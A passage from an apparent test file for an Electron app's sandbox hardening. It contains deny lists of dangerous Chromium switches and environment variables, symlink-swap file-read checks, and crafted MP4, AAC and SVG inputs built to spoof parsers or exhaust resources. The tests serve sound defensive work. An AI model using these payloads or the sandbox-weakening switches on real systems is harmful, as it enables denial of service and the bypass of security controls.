    assert.equal(await new FakeResponse().text(), "ok");
    // Stale-epoch Blob.text() and fetch() must NEVER settle (.then/.catch/.finally stay silent).
    let staleSettled = 0;
    const staleBlobP = new FakeBlob().text().then(
      () => { staleSettled++; },
      () => { staleSettled++; },
    );
    const staleFetchP = (fakeTarget.fetch as () => Promise<string>)().then(
      () => { staleSettled++; },
      () => { staleSettled++; },
    );
    epoch = 2; // epoch advanced before native promises resolved
    resolveBlob("stale");
    resolveFetch("stale");
    await new Promise((r) => setTimeout(r, 25));
    assert.equal(staleSettled, 0, "stale-epoch Blob.text() and fetch() must never fire callbacks in Epoch 2");
    void staleBlobP;
    void staleFetchP;
    // Inactive (stopped) calls also stay pending.
    active = false;
    let stoppedSettled = 0;
    void new FakeResponse().text().then(() => { stoppedSettled++; });
    await new Promise((r) => setTimeout(r, 20));
    assert.equal(stoppedSettled, 0, "stopped-frame Response.text() must never resolve");
    // Ensure graphics & audio guard helpers accept asyncEpoch cleanly in isolated child checks.
    assert.equal(typeof installGraphicsAllocationGuards, "function");
    assert.equal(typeof installAudioAllocationGuards, "function");
  }

  // 5. Electron packaged fatal switches: keychain downgrade, disable-features, Blink features, localhost/TLS/proxy switches.
  for (const sw of [
    "use-mock-keychain",
    "password-store",
    "disable-features",
    "allow-insecure-localhost",
    "enable-blink-features",
    "disable-blink-features",
    "ignore-certificate-errors",
    "ignore-certificate-errors-spki-list",
    "proxy-server",
    "proxy-pac-url",
    "proxy-bypass-list",
    "host-resolver-rules",
    "disk-cache-dir",
  ]) {
    assert.ok(FATAL_PACKAGED_CHROMIUM_SWITCHES.includes(sw), `Expected ${sw} in FATAL_PACKAGED_CHROMIUM_SWITCHES`);
    assert.ok(DANGEROUS_PACKAGED_CHROMIUM_SWITCHES.includes(sw), `Expected ${sw} in DANGEROUS_PACKAGED_CHROMIUM_SWITCHES`);
  }
  assert.deepEqual(
    findFatalPackagedChromiumSwitches([
      "/app/OmniSynth",
      "--use-mock-keychain",
      "--password-store=basic",
      "--disable-features=SitePerProcess",
      "--allow-insecure-localhost",
      "--enable-blink-features=MojoJS",
    ]),
    ["use-mock-keychain", "password-store", "disable-features", "allow-insecure-localhost", "enable-blink-features"],
  );

  // 6. readRegularFileBounded rejects parent-directory symlink swaps and post-consent (dev, ino) file swaps,
  //    and electron/bridge.ts + electron/main.ts re-verify each grant entry individually with (dev, ino).
  {
    const { statSync } = await import("node:fs");
    const root = mkdtempSync(join(tmpdir(), "omnisynth-toctou-"));
    try {
      const realDir = join(root, "real");
      const decoyDir = join(root, "decoy");
      mkdirSync(realDir);
      mkdirSync(decoyDir);
      const benign = join(realDir, "note.txt");
      const secret = join(decoyDir, "note.txt");
      writeFileSync(benign, "hello");
      writeFileSync(secret, "SECRET_TOKEN");
      const stBenign = statSync(benign);
      const stSecret = statSync(secret);

      // Normal consented read with matching (dev, ino) and non-symlink ancestors succeeds.
      const realBenign = realpathSync(benign);
      assert.equal(
        readRegularFileBounded(realBenign, 1024, {
          noFollow: true,
          noFollowAncestors: true,
          expectedDev: stBenign.dev,
          expectedIno: stBenign.ino,
        }).toString("utf8"),
        "hello",
      );

      // Swapped file identity (different inode at same path) is rejected fail-closed.
      assert.throws(
        () =>
          readRegularFileBounded(realBenign, 1024, {
            noFollow: true,
            noFollowAncestors: true,
            expectedDev: stSecret.dev,
            expectedIno: stSecret.ino,
          }),
        /file identity changed/,
      );

      // Parent-directory symlink pointing to decoyDir is rejected even though final basename is a regular file.
      const linkParent = join(root, "stage-dir");
      symlinkSync(decoyDir, linkParent);
      assert.throws(
        () =>
          readRegularFileBounded(join(linkParent, "note.txt"), 1024, {
            noFollow: true,
            noFollowAncestors: true,
          }),
        /symlinked ancestor directory/,
      );
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
    const bridgeSrc = readFileSync(join(process.cwd(), "electron", "bridge.ts"), "utf8");
    const mainSrc = readFileSync(join(process.cwd(), "electron", "main.ts"), "utf8");
    assert.match(bridgeSrc, /entries\.push\(\{\s*realPath:\s*check\.realPath,\s*dev:\s*check\.dev,\s*ino:\s*check\.ino\s*\}\)/);
    assert.match(bridgeSrc, /this\.readAttachments\(grant\.entries,\s*reverifyEntry\)/);
    assert.match(mainSrc, /noFollowAncestors:\s*true/);
    assert.match(mainSrc, /expectedDev:\s*entry\.dev/);
    assert.match(mainSrc, /expectedIno:\s*entry\.ino/);
    assert.match(mainSrc, /reverify\?\.\(entry\)/);
  }
});

test("Pass 53: MP4 metadata-box/fourcc & <=768B AAC PCE bounds, OfflineAudioContext slot & cross-epoch async/stream/worklet guards, SVG <style>/CTM/viewBox/pattern/live-DOM bounds, and packaged Electron switch/env/CSP hardening", async () => {
  const { estimateEncodedAudioSamples } = await import("../../shared/audio-budget.ts");
  const { inspectSvgPayload } = await import("../../shared/graphics-budget.ts");
  const {
    BLOCKED_NAVIGATOR_GETTERS,
    BLOCKED_SANDBOX_SVG_TAGS,
  } = await import("../../shared/frame-sandbox.ts");
  const { createWorkletModuleAnalyzer, installWorkletAddModuleGuard } = await import("../../shared/worklet-guard.ts");
  const {
    FATAL_PACKAGED_CHROMIUM_SWITCHES,
    SCRUBBED_PACKAGED_ENV_VARS,
    findFatalPackagedChromiumSwitches,
    findFatalPackagedEnvVars,
  } = await import("../../electron/ipc-guard.ts");
  const { sanitizedChildEnv } = await import("../env.ts");

  const u32 = (n: number) => {
    const b = Buffer.alloc(4);
    b.writeUInt32BE(n >>> 0, 0);
    return b;
  };
  const u16 = (n: number) => {
    const b = Buffer.alloc(2);
    b.writeUInt16BE(n & 0xffff, 0);
    return b;
  };
  const box = (type: string, ...parts: Buffer[]) => {
    const body = Buffer.concat(parts);
    return Buffer.concat([u32(8 + body.length), Buffer.from(type, "ascii"), body]);
  };
  const fullBox = (type: string, vf: number, ...parts: Buffer[]) => box(type, u32(vf), ...parts);
  const ftyp = box("ftyp", Buffer.from("isom", "ascii"), u32(0), Buffer.from("isom", "ascii"));

  // 1. MP4 auxiliary-container hdlr("vide") spoofing + unlisted ms\x00\x55 fourcc, and gmhd mdhd overwrite must fail closed.
  {
    const mvhd = fullBox("mvhd", 0, u32(0), u32(0), u32(48000), u32(1024), Buffer.alloc(80));
    const mdhd1k = fullBox("mdhd", 0, u32(0), u32(0), u32(1000), u32(2000), Buffer.alloc(4));
    const mdhd48k = fullBox("mdhd", 0, u32(0), u32(0), u32(48000), u32(1), Buffer.alloc(4));
    const hdlrSoun = fullBox("hdlr", 0, u32(0), Buffer.from("soun", "ascii"), Buffer.alloc(13));
    const hdlrVide = fullBox("hdlr", 0, u32(0), Buffer.from("vide", "ascii"), Buffer.alloc(13));
    const hdlrMdir = fullBox("hdlr", 0, u32(0), Buffer.from("mdir", "ascii"), Buffer.alloc(13));

    const sowtEntry = box("sowt", Buffer.alloc(6), u16(1), Buffer.alloc(8), u16(1), u16(16), u32(0), u16(0), u16(0));
    const stsdSowt = fullBox("stsd", 0, u32(1), sowtEntry);
    const stsz2k = fullBox("stsz", 0, u32(2), u32(2000));
    const stts2k = fullBox("stts", 0, u32(1), u32(2000), u32(1));
    const gmhdSpoofMdhd = box("gmhd", mdhd48k);
    const spoofMdhdMp4 = Buffer.concat([
      ftyp,
      box("moov", mvhd, box("trak", box("mdia", mdhd1k, hdlrSoun, box("minf", box("stbl", stsdSowt, stts2k, stsz2k))), gmhdSpoofMdhd)),
    ]);
    assert.equal(
      estimateEncodedAudioSamples(spoofMdhdMp4, 32_000_000, 48_000).ok,
      false,
      "MP4 with decoy mdhd inside gmhd must fail closed",
    );

    const msMp3Entry = Buffer.concat([
      u32(36),
      Buffer.from([0x6d, 0x73, 0x00, 0x55]), // ms\x00\x55 (MP3)
      Buffer.alloc(6),
      u16(1),
      Buffer.alloc(8),
      u16(2),
      u16(16),
      u32(0),
      u16(8000),
      u16(0),
    ]);
    const stsdMsMp3 = fullBox("stsd", 0, u32(1), msMp3Entry);
    const decoySowtTrack = box(
      "trak",
      box("mdia", fullBox("mdhd", 0, u32(0), u32(0), u32(48000), u32(1), Buffer.alloc(4)), hdlrSoun, box("minf", box("stbl", stsdSowt, fullBox("stsz", 0, u32(2), u32(1))))),
    );
    const spoofHdlrMp4 = Buffer.concat([
      ftyp,
      box("moov", mvhd, box("trak", box("mdia", mdhd1k, box("minf", box("stbl", stsdMsMp3, stts2k, stsz2k))), box("gmhd", hdlrVide)), decoySowtTrack),
    ]);
    assert.equal(
      estimateEncodedAudioSamples(spoofHdlrMp4, 32_000_000, 48_000).ok,
      false,
      "MP4 with ms\\x00\\x55 audio track + gmhd hdlr(vide) must fail closed",
    );
    // Even with a real mdia/hdlr(vide), an audio-exclusive ms\x00\x55 fourcc with samples must fail closed.
    const videWithMsMp3 = Buffer.concat([
      ftyp,
      box("moov", mvhd, box("trak", box("mdia", mdhd1k, hdlrVide, box("minf", box("stbl", stsdMsMp3, stts2k, stsz2k)))), decoySowtTrack),
    ]);
    assert.equal(
      estimateEncodedAudioSamples(videWithMsMp3, 32_000_000, 48_000).ok,
      false,
      "MP4 hdlr(vide) track carrying ms\\x00\\x55 fourcc must fail closed",
    );
    // Benign MP4 with udta/meta/hdlr("mdir") and valid soun track remains accepted.
    const benignMetaMp4 = Buffer.concat([
      ftyp,
      box("moov", mvhd, decoySowtTrack, box("udta", fullBox("meta", 0, hdlrMdir))),
    ]);
    assert.equal(
      estimateEncodedAudioSamples(benignMetaMp4, 32_000_000, 48_000).ok,
      true,
      "benign MP4 with udta/meta/hdlr(mdir) must remain allowed",
    );
  }

  // 2. MP4 AAC & ADTS AAC <= 768 B/ch opaque ID_SCE + in-band ID_PCE + concatenated 4-byte silent blocks.
  {
    const bitsToBytes = (bits: string) => {
      let s = bits;
      while (s.length % 8) s += "0";
      const out = Buffer.alloc(s.length / 8);
      for (let i = 0; i < out.length; i++) out[i] = parseInt(s.slice(i * 8, i * 8 + 8), 2);
      return out;
    };
    const bstr = (v: number, n: number) => v.toString(2).padStart(n, "0");
    const buildPceBits = () => {
      let s = bstr(5, 3) + bstr(0, 4) + bstr(1, 2) + bstr(3, 4);
      s += bstr(15, 4) + bstr(1, 4) + bstr(0, 4) + bstr(0, 2) + bstr(0, 3) + bstr(0, 4) + "000";
      for (let i = 0; i < 15; i++) s += "1" + bstr(i, 4);
      s += "1" + bstr(15, 4);
      while (s.length % 8) s += "0";
      s += bstr(0, 8);
      return s;
    };
    const idEnd = bstr(7, 3);
    const silentSce = bstr(0, 3) + bstr(0, 4) + bstr(0, 8) + "0" + "00" + "0" + bstr(0, 6) + "0" + "0" + "0" + "0";
    // Trivial TNS (tns_data_present=1, n_filt=0) followed by ID_END + ID_PCE must be detected directly as "pce".
    const tnsZeroSce = bstr(0, 3) + bstr(0, 4) + bstr(0, 8) + "0" + "00" + "0" + bstr(0, 6) + "0" + "0" + "1" + "00" + "0";
    const tnsZeroBlock = bitsToBytes(tnsZeroSce + idEnd);
    const pceBlock = bitsToBytes(buildPceBits() + silentSce + idEnd);
    const silentBlock = bitsToBytes(silentSce + idEnd);
    // Truly opaque block (pulse_data_present=1 -> cannot skip) followed by 185 silent 4-byte blocks inside <=768 B!
    const opaquePulseBlock = bitsToBytes(bstr(0, 3) + bstr(0, 4) + bstr(0, 8) + "0" + "00" + "0" + bstr(0, 6) + "0" + "1" + "00000000000000000000");
    const makeAdts = (payload: Buffer) => {
      const frameLen = 7 + payload.length;
      const h = Buffer.alloc(7);
      h[0] = 0xff;
      h[1] = 0xf1;
      h[2] = (1 << 6) | (3 << 2);
      h[3] = (1 << 6) | ((frameLen >> 11) & 0x03);
      h[4] = (frameLen >> 3) & 0xff;
      h[5] = ((frameLen & 0x07) << 5) | 0x1f;
      h[6] = 0xfc;
      return Buffer.concat([h, payload]);
    };
    // Direct detection of ID_PCE after trivial tns_data_present=1, n_filt=0 block.
    assert.equal(
      estimateEncodedAudioSamples(makeAdts(Buffer.concat([tnsZeroBlock, pceBlock])), 32_000_000, 48_000).ok,
      false,
      "ADTS frame with tns_data_present=1 (n_filt=0) followed by ID_PCE must be rejected",
    );
    // Opaque <=768 B/ch multi-block ADTS stream must bill all concatenated blocks at MAX_AAC_PCE_CHANNELS.
    const packed766 = Buffer.concat([opaquePulseBlock, ...Array.from({ length: 185 }, () => silentBlock)]);
    assert.ok(packed766.length <= 768);
    const adts10 = Buffer.concat(Array.from({ length: 10 }, () => makeAdts(packed766)));
    assert.equal(
      estimateEncodedAudioSamples(adts10, 32_000_000, 48_000).ok,
      false,
      "10x <=768B opaque multi-block ADTS frames must be billed at MAX_AAC_PCE_CHANNELS (>32M) and rejected",
    );
    // Same <=768 B/ch multi-block attack in MP4 mp4a (1 opaque packet + 10 clean 768B multi-block packets).
    const makeAacMp4 = (samples: Buffer[]) => {
      const asc = Buffer.from([0x11, 0x88]);
      const decSpec = Buffer.concat([Buffer.from([0x05, asc.length]), asc]);
      const decCfg = Buffer.concat([Buffer.from([0x04, 13 + decSpec.length, 0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]), decSpec]);
      const esBody = Buffer.concat([Buffer.from([0x00, 0x01, 0x00]), decCfg, Buffer.from([0x06, 0x01, 0x02])]);
      const esds = fullBox("esds", 0, Buffer.from([0x03, esBody.length]), esBody);
      const mp4a = box("mp4a", Buffer.alloc(6), u16(1), Buffer.alloc(8), u16(1), u16(16), u32(0), u16(48000), u16(0), esds);
      const stsd = fullBox("stsd", 0, u32(1), mp4a);
      const stts = fullBox("stts", 0, u32(1), u32(samples.length), u32(1024));
      const stsc = fullBox("stsc", 0, u32(1), u32(1), u32(samples.length), u32(1));
      const stsz = fullBox("stsz", 0, u32(0), u32(samples.length), ...samples.map((s) => u32(s.length)));
      const mvhd = fullBox("mvhd", 0, u32(0), u32(0), u32(48000), u32(samples.length * 1024), Buffer.alloc(80));
      const mdhd = fullBox("mdhd", 0, u32(0), u32(0), u32(48000), u32(samples.length * 1024), Buffer.alloc(4));
      const hdlr = fullBox("hdlr", 0, u32(0), Buffer.from("soun", "ascii"), Buffer.alloc(13));
      const payload = Buffer.concat(samples);
      const build = (off: number) => {
        const stco = fullBox("stco", 0, u32(1), u32(off));
        const stbl = box("stbl", stsd, stts, stsc, stsz, stco);
        return Buffer.concat([ftyp, box("moov", mvhd, box("trak", box("mdia", mdhd, hdlr, box("minf", stbl)))), box("mdat", payload)]);
      };
      const probe = build(0);
      return build(probe.length - payload.length);
    };
    const clean768 = Buffer.concat(Array.from({ length: 192 }, () => silentBlock));
    assert.equal(clean768.length, 768);
    // Realistic 27-byte opaque packet: 6-byte opaque ID_SCE (pulse=1) + 21-byte 32ch ID_PCE.
    const opaquePceSample = Buffer.concat([opaquePulseBlock, pceBlock]);
    assert.ok(opaquePceSample.length >= 10 && opaquePceSample.length <= 768);
    const mp4OpaqueMulti = makeAacMp4([opaquePceSample, ...Array.from({ length: 10 }, () => clean768)]);
    assert.equal(
      estimateEncodedAudioSamples(mp4OpaqueMulti, 32_000_000, 48_000).ok,
      false,
      "MP4 mp4a with opaque sample + 10x 768B multi-block samples must bill at MAX_AAC_PCE_CHANNELS (>32M) and reject",
    );
  }

  // 3. OfflineAudioContext duplicate startRendering() slot-release bypass, AudioContext/OfflineAudioContext
  //    suspend/resume/close epoch gating, Worklet.addModule epoch gating, and Response/Request.blob +
  //    CSSStyleSheet.replace lock-collision epoch gating (isolated subprocess).
  {
    const audioUrl = pathToFileURL(resolve("shared/audio-budget.ts")).href;
    const graphicsUrl = pathToFileURL(resolve("shared/graphics-budget.ts")).href;
    const frameUrl = pathToFileURL(resolve("shared/frame-sandbox.ts")).href;
    const workletUrl = pathToFileURL(resolve("shared/worklet-guard.ts")).href;
    const script = `
      import assert from "node:assert/strict";
      let epoch = 1;
      let active = true;
      const asyncEpoch = { getEpoch: () => epoch, isActive: () => active };

      // Fake OfflineAudioContext & AudioContext
      let resolveSuspend;
      let resolveAcResume;
      class FakeOac {
        constructor(ch, len, sr) { this.ch = ch; this.len = len; this.sr = sr; this._started = false; }
        startRendering() {
          if (this._started) return Promise.reject(new Error("InvalidStateError"));
          this._started = true;
          return new Promise(() => {}); // stays active/suspended
        }
        suspend() { return new Promise((r) => { resolveSuspend = r; }); }
        resume() { return Promise.resolve(); }
      }
      let nativeAcCloses = 0;
      class FakeAc {
        close() { nativeAcCloses++; return Promise.resolve(); }
        suspend() { return Promise.resolve(); }
        resume() { return new Promise((r) => { resolveAcResume = r; }); }
      }
      globalThis.OfflineAudioContext = FakeOac;
      globalThis.AudioContext = FakeAc;

      // Fake Response/Request/Blob/CSSStyleSheet (installGraphicsAllocationGuards runs BEFORE installReusedFrameAsyncGuards)
      let resolveRespBlob;
      let resolveSheetReplace;
      class FakeBlob {
        constructor(parts = [], opts = {}) { this._data = new Uint8Array(4); this.type = opts.type ?? ""; }
        get size() { return this._data.byteLength; }
        slice() { return this; }
        arrayBuffer() { return Promise.resolve(this._data.buffer); }
        text() { return Promise.resolve("ok"); }
        bytes() { return Promise.resolve(this._data); }
      }
      class FakeResponse {
        blob() { return new Promise((r) => { resolveRespBlob = r; }); }
        formData() { return new Promise((r) => setTimeout(() => r({}), 10)); }
        text() { return Promise.resolve("ok"); }
        arrayBuffer() { return Promise.resolve(new ArrayBuffer(1)); }
        json() { return Promise.resolve({}); }
        bytes() { return Promise.resolve(new Uint8Array(1)); }
      }
      class FakeCSSStyleSheet {
        insertRule() { return 0; }
        replaceSync() {}
        replace() { return new Promise((r) => { resolveSheetReplace = r; }); }
      }
      globalThis.Blob = FakeBlob;
      globalThis.Response = FakeResponse;
      globalThis.Request = FakeResponse;
      globalThis.CSSStyleSheet = FakeCSSStyleSheet;

      // Fake Worklet + fetch
      let origAddCalls = 0;
      let resolveWorkletFetch;
      class FakeWorklet {
        addModule() { origAddCalls++; return Promise.resolve(); }
      }
      globalThis.Worklet = FakeWorklet;
      globalThis.AudioWorklet = FakeWorklet;
      globalThis.fetch = () => new Promise((r) => { resolveWorkletFetch = r; });

      const { installAudioAllocationGuards } = await import(${JSON.stringify(audioUrl)});
      const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
      const { installReusedFrameAsyncGuards } = await import(${JSON.stringify(frameUrl)});
      const { createWorkletModuleAnalyzer, installWorkletAddModuleGuard } = await import(${JSON.stringify(workletUrl)});

      installWorkletAddModuleGuard(createWorkletModuleAnalyzer, { label: "test", asyncEpoch });
      installGraphicsAllocationGuards({ asyncEpoch });
      const releasedSlots = [];
      installAudioAllocationGuards({
        maxLiveOfflineAudioContexts: 2,
        maxLiveAudioContexts: 2,
        asyncEpoch,
        onAudioContextCreated: (_ctx, release) => { releasedSlots.push(release); },
      });
      installReusedFrameAsyncGuards({ label: "test", getEpoch: () => epoch, isActive: () => active, scopeFetch: true });

      // A. Duplicate startRendering() rejection must NOT release liveOfflineContexts slot!
      const o1 = new OfflineAudioContext(1, 128, 48000);
      o1.startRendering();
      await assert.rejects(() => o1.startRendering(), /InvalidStateError/);
      const o2 = new OfflineAudioContext(1, 128, 48000);
      o2.startRendering();
      await assert.rejects(() => o2.startRendering(), /InvalidStateError/);
      assert.throws(() => new OfflineAudioContext(1, 128, 48000), /Active OfflineAudioContext limit exceeded/);

      // B. onAudioContextCreated releaseSlot frees liveContexts immediately even if raw close was used.
      const a1 = new AudioContext();
      const a2 = new AudioContext();
      assert.throws(() => new AudioContext(), /Active AudioContext limit exceeded/);
      releasedSlots[0]();
      const a3 = new AudioContext();
      assert.ok(a1 && a2 && a3);

      // C. Epoch-gating for Response.blob, CSSStyleSheet.replace, OfflineAudioContext.suspend,
      //    AudioContext.resume, Worklet.addModule, Response.formData, ReadableStream.values, and WritableStream.write.
      let staleCallbacks = 0;
      void new Response().blob().then(() => staleCallbacks++, () => staleCallbacks++);
      void new CSSStyleSheet().replace("a{}").then(() => staleCallbacks++, () => staleCallbacks++);
      void o1.suspend(0.01).then(() => staleCallbacks++, () => staleCallbacks++);
      void a1.resume().then(() => staleCallbacks++, () => staleCallbacks++);
      void new FakeWorklet().addModule("data:text/javascript,1").then(() => staleCallbacks++, () => staleCallbacks++);
      void new Response().formData().then(() => staleCallbacks++, () => staleCallbacks++);

      let streamWriteFired = 0;
      let strategySizeFired = 0;
      const ws = new WritableStream(
        { write() { streamWriteFired++; } },
        { highWaterMark: 1, size() { strategySizeFired++; return 1; } },
      );
      const rs = new ReadableStream(
        { start(c) { c.enqueue("a"); c.close(); } },
        { highWaterMark: 1, size() { return 1; } },
      );
      const valsIter = rs.values();
      void valsIter.next().then(() => staleCallbacks++, () => staleCallbacks++);

      epoch = 2; // Advance epoch before pending operations complete!
      resolveRespBlob(new FakeBlob());
      resolveSheetReplace(new CSSStyleSheet());
      resolveSuspend();
      resolveAcResume();
      resolveWorkletFetch({
        ok: true,
        status: 200,
        headers: new Headers({ "content-type": "text/javascript" }),
        body: null,
        arrayBuffer: async () => new TextEncoder().encode("export const x = 1;").buffer,
      });
      // Piping into an Epoch-1 WritableStream during Epoch 2 must not invoke Epoch-1 write OR strategy size callbacks.
      const writer = ws.getWriter();
      await writer.write("late-chunk").catch(() => {});
      // Inactive-frame AudioContext.close() must still invoke native close() and free the slot without settling to untrusted code.
      active = false;
      const closesBefore = nativeAcCloses;
      void a3.close().then(() => staleCallbacks++, () => staleCallbacks++);
      await new Promise((r) => setTimeout(r, 35));
      assert.equal(nativeAcCloses, closesBefore + 1, "inactive-epoch AudioContext.close() must still invoke native teardown");
      active = true;
      const a4 = new AudioContext();
      assert.ok(a4, "AudioContext slot must be freed after inactive-epoch close()");
      assert.equal(staleCallbacks, 0, "stale-epoch promises across blob/replace/suspend/resume/addModule/formData/values/close must never settle");
      assert.equal(origAddCalls, 0, "stale-epoch addModule must abort before invoking native origAdd");
      assert.equal(streamWriteFired, 0, "stale-epoch WritableStream write callback must never run in Epoch 2");
      assert.equal(strategySizeFired, 0, "stale-epoch queuing-strategy size callback must never run in Epoch 2");
      console.log("PASS53_ASYNC_OK");
    `;
    const run = spawnSync(process.execPath, ["--input-type=module", "-e", script], { encoding: "utf8", timeout: 15_000 });
    assert.equal(run.status, 0, `Pass 53 async/slot child test failed:\n${run.stderr}`);
    assert.match(run.stdout, /PASS53_ASYNC_OK/);
  }

  // 4. BLOCKED_NAVIGATOR_GETTERS & live-DOM BLOCKED_SANDBOX_SVG_TAGS (+ cli/browser.ts mirror).
  for (const getter of ["permissions", "mediaCapabilities", "userAgentData", "requestMediaKeySystemAccess"]) {
    assert.ok(BLOCKED_NAVIGATOR_GETTERS.includes(getter), `Expected ${getter} in BLOCKED_NAVIGATOR_GETTERS`);
  }
  for (const tag of ["pattern", "mask", "marker", "clippath"]) {
    assert.equal(BLOCKED_SANDBOX_SVG_TAGS.has(tag), true, `Expected ${tag} in BLOCKED_SANDBOX_SVG_TAGS`);
  }
  const browserSrc = readFileSync(join(process.cwd(), "cli", "browser.ts"), "utf8");
  assert.match(browserSrc, /BLOCKED_SVG_TAGS = new Set\(\[[^\]]*"pattern"[^\]]*"mask"[^\]]*"marker"[^\]]*"clippath"/);

  // 5. SVG <style> url(#id), inline style comment bypass, anonymous <g>/<use> CTM scale,
  //    patternTransform downscale, fixed-dim viewBox scale/shrink, font-size-adjust, and cumulative path d.
  {
    const svgBuf = (s: string) => Buffer.from(s, "utf8");
    const stylePatternDag =
      '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs>' +
      '<pattern id="p1" width="0.5" height="0.5"><rect class="c1" width="10" height="10"/></pattern>' +
      '<pattern id="p2" width="0.5" height="0.5"><rect class="c2" width="10" height="10"/></pattern>' +
      '</defs><style>.c1{fill:url(#p2)}.c2{fill:url(#p1)}</style><rect width="64" height="64" fill="url(#p1)"/></svg>';
    const inlineCommentCycle =
      '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs>' +
      '<pattern id="p1" width="0.5" height="0.5"><rect width="10" height="10" style=\'fill: url("#p2" /* */)\'/></pattern>' +
      '<pattern id="p2" width="0.5" height="0.5"><rect width="10" height="10" style=\'fill: url("#p1" /* */)\'/></pattern>' +
      '</defs><rect width="64" height="64" fill="url(#p1)"/></svg>';
    const anonUseScaleChain =
      '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs>' +
      '<g id="g2"><rect width="10" height="10"/></g>' +
      '<g id="g1"><use href="#g2" transform="scale(32)"/></g>' +
      '</defs><g transform="scale(32)"><use href="#g1"/></g></svg>';
    const patternDownscale =
      '<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs>' +
      '<pattern id="p" patternUnits="userSpaceOnUse" width="10" height="10" patternTransform="scale(0.0001)"><rect width="10" height="10"/></pattern>' +
      '</defs><rect width="4096" height="4096" fill="url(#p)"/></svg>';
    const patternMatrixDownscale =
      '<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs>' +
      '<pattern id="p" patternUnits="userSpaceOnUse" width="10" height="10" patternTransform="matrix(0.0001 0 0 0.0001 0 0)"><rect width="10" height="10"/></pattern>' +
      '</defs><rect width="4096" height="4096" fill="url(#p)"/></svg>';
    const tinyViewBoxMagnify =
      '<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096" viewBox="0 0 0.001 0.001"><rect width="1" height="1"/></svg>';
    const nestedViewBoxMagnify =
      '<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096" viewBox="0 0 4096 4096"><svg viewBox="0 0 8 8"><rect width="8" height="8"/></svg></svg>';
    const hugeViewBoxPatternShrink =
      '<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096" viewBox="0 0 65536 65536"><defs>' +
      '<pattern id="p" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern>' +
      '</defs><rect width="65536" height="65536" fill="url(#p)"/></svg>';
    const fontSizeAdjust =
      '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><style>text{font-size-adjust:1000}</style><text y="10">A</text></svg>';
    const cumulativePath =
      `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><filter id="f"><feGaussianBlur stdDeviation="4"/></filter></defs><path filter="url(#f)" d="M0 0 ${"h 4000 ".repeat(20)}"/></svg>`;

    for (const [label, svg] of [
      ["<style> url(#id) cycle", stylePatternDag],
      ["inline style url(/* */ '#id') comment cycle", inlineCommentCycle],
      ["anonymous <g>/<use> transitive CTM scale", anonUseScaleChain],
      ["patternTransform scale() downscale", patternDownscale],
      ["patternTransform matrix() downscale", patternMatrixDownscale],
      ["fixed-dim tiny viewBox magnification", tinyViewBoxMagnify],
      ["nested SVG omitted-dim viewBox magnification", nestedViewBoxMagnify],
      ["fixed-dim huge viewBox pattern shrink", hugeViewBoxPatternShrink],
      ["CSS font-size-adjust", fontSizeAdjust],
      ["cumulative relative path d extent", cumulativePath],
    ] as const) {
      assert.equal(inspectSvgPayload(svgBuf(svg)).ok, false, `SVG ${label} must be rejected`);
    }
    // Benign 256x256 icon with 24x24 viewBox (10.67x <= 64) and a single in-bounds arc remain allowed.
    assert.equal(
      inspectSvgPayload(svgBuf('<svg xmlns="http://www.w3.org/2000/svg" width="256" height="256" viewBox="0 0 24 24"><path d="M2 2 L22 22"/></svg>')).ok,
      true,
      "benign icon SVG with 24x24 viewBox scaled to 256x256 must remain allowed",
    );
    assert.equal(
      inspectSvgPayload(svgBuf('<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><filter id="f"><feGaussianBlur stdDeviation="2"/></filter></defs><path filter="url(#f)" d="M 0 0 a 8192 8192 0 1 1 8192 8192"/></svg>')).ok,
      true,
      "single in-bounds filtered SVG arc must not be rejected by cumulative travel budget",
    );
  }

  // 6. Electron packaged switch denylist, HasVar env checks, OpenSSL/CA env stripping, synchronous exit, and packaged CSP.
  for (const sw of [
    "enable-tracing",
    "enable-tracing-output",
    "trace-to-file-name",
    "enable-blink-test-features",
    "enable-experimental-web-platform-features",
    "expose-internals-for-testing",
    "auth-server-allowlist",
    "auth-negotiate-delegate-allowlist",
    "auth-server-whitelist",
    "auth-negotiate-delegate-whitelist",
    "no-proxy-server",
    "explicitly-allowed-ports",
    "origin-to-force-quic-on",
    "force-quic-on",
    "ignore-urlfetcher-cert-requests",
    "use-file-for-fake-video-capture",
    "use-fake-ui-for-media-stream",
    "disable-ipc-flooding-protection",
    "disable-gpu-watchdog",
    "disable-domain-blocking-for-3d-apis",
    "disable-gpu-process-crash-limit",
    "allow-no-sandbox-job",
    "no-sandbox-and-elevated",
  ]) {
    assert.ok(FATAL_PACKAGED_CHROMIUM_SWITCHES.includes(sw), `Expected ${sw} in FATAL_PACKAGED_CHROMIUM_SWITCHES`);
  }
  assert.deepEqual(
    findFatalPackagedChromiumSwitches([
      "/app/OmniSynth",
      "--enable-tracing=*",
      "--enable-tracing-output=/tmp/t.json",
      "--enable-blink-test-features",
      "--auth-server-allowlist=*",
      "--explicitly-allowed-ports=22",
    ]),
    ["enable-tracing", "enable-tracing-output", "enable-blink-test-features", "auth-server-allowlist", "explicitly-allowed-ports"],
  );
  assert.deepEqual(
    findFatalPackagedEnvVars({
      ELECTRON_ENABLE_LOGGING: "0",
      ELECTRON_DISABLE_SANDBOX: "",
      ELECTRON_NO_ASAR: "0",
      SSL_CERT_FILE: "/tmp/ca.pem",
      SSL_CERT_DIR: "/tmp/certs",
      OPENSSL_CONF: "/tmp/openssl.cnf",
      OPENSSL_MODULES: "/tmp/mods",
      OPENSSL_ENGINES: "/tmp/engs",
    }),
    [
      "ELECTRON_ENABLE_LOGGING",
      "ELECTRON_DISABLE_SANDBOX",
      "ELECTRON_NO_ASAR",
      "SSL_CERT_FILE",
      "SSL_CERT_DIR",
      "OPENSSL_CONF",
      "OPENSSL_MODULES",
      "OPENSSL_ENGINES",
    ],
  );
